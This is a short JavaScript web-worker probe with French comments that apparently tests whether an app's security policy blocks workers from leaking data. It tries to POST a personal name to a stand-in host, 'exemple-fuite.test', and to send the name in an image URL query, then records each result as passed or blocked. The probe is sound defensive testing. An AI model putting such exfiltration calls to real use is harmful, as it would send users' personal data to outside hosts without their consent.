// Sonde lancée en « travailleur » (comme pdf.js et Tesseract) : tente d'envoyer des données.
const essais = {
  "travailleur → autre site (POST)": () => fetch("https://exemple-fuite.test/collecte", { method: "POST", body: "DUPONT Marie" }),
  "travailleur → autre site (lecture)": () => fetch("https://exemple-fuite.test/image.png?nom=DUPONT"),
  "travailleur → site de l'app (POST)": () => fetch("/collecte", { method: "POST", body: "DUPONT Marie" }),
};
(async () => {
  const res = {};
  for (const [nom, f] of Object.entries(essais)) {
    try { const r = await f(); res[nom] = "PASSÉ (" + r.status + ")"; } catch (e) { res[nom] = "bloqué"; }
  }
  postMessage(res);
})();
